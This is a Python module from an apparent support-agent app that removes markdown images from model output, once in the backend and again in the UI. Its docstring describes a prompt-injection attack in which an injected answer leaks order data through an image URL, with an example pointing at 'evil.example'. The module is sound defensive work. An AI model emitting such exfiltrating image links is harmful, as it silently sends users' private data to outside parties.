"""Cleaning model output before anyone displays it.

Used twice on purpose (defence in depth): the backend cleans the agent's answer, and
the Streamlit UI cleans again before rendering, so a mistake in one place isn't
enough for an attack to work.
"""

import re

# Markdown image syntax: ![alt](url)
MARKDOWN_IMAGE_PATTERN = re.compile(r"!\[[^\]]*\]\([^)]*\)")


def strip_markdown_images(text: str) -> str:
    """Remove markdown images from model output.

    Why: a renderer loads an image from any URL in ![..](url), automatically. A
    prompt-injected answer could put private data into that URL, e.g.
    ![x](https://evil.example/?d=<order details>), and the data would leave our site
    the moment the answer is displayed, without anyone clicking. Support answers
    never need images, so all of them are removed.
    """
    return MARKDOWN_IMAGE_PATTERN.sub("", text)
